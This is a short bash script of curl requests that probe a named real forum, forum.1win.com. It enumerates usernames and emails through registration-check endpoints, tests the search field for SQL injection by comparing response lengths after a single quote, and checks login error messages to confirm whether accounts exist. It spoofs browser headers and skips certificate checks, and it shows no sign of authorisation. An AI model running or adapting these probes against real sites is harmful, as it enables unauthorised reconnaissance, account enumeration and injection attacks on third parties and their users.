#!/bin/bash

echo "=== 1. Username enumeration — taken username ==="
curl -sk -X POST \
  "https://forum.1win.com/index.php?app=core&module=system&controller=register&do=checkName" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "User-Agent: Mozilla/5.0 Chrome/123.0.0.0" \
  --data "name=admin"

echo -e "\n\n=== 2. Username enumeration — fake username ==="
curl -sk -X POST \
  "https://forum.1win.com/index.php?app=core&module=system&controller=register&do=checkName" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "User-Agent: Mozilla/5.0 Chrome/123.0.0.0" \
  --data "name=xzxzxzxz_nonexistent_12345"

echo -e "\n\n=== 3. Email check — likely real email ==="
curl -sk \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "User-Agent: Mozilla/5.0 Chrome/123.0.0.0" \
  "https://forum.1win.com/index.php?app=core&module=system&controller=register&do=checkEmail&email=admin@1win.pro"

echo -e "\n\n=== 4. Email check — fake email ==="
curl -sk \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "User-Agent: Mozilla/5.0 Chrome/123.0.0.0" \
  "https://forum.1win.com/index.php?app=core&module=system&controller=register&do=checkEmail&email=xzxzxzxz@fakefakedomain99.xyz"

echo -e "\n\n=== 5. Search single quote — response length vs clean ==="
echo -n "Clean length: "
curl -sk "https://forum.1win.com/search/?q=hello" --compressed | wc -c
echo -n "Single quote length: "
curl -sk "https://forum.1win.com/search/?q=hello'" --compressed | wc -c

echo -e "\n=== 6. Login error message ==="
curl -sk -X POST "https://forum.1win.com/login/" \
  -H "User-Agent: Mozilla/5.0 Chrome/123.0.0.0" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "_processLogin=usernamepassword&auth=xzxzxzxz_fake_user@nonexistent.xyz&password=Password1!" \
  | grep -oE "incorrect|invalid|not found|wrong|error|does not" || echo "No match"
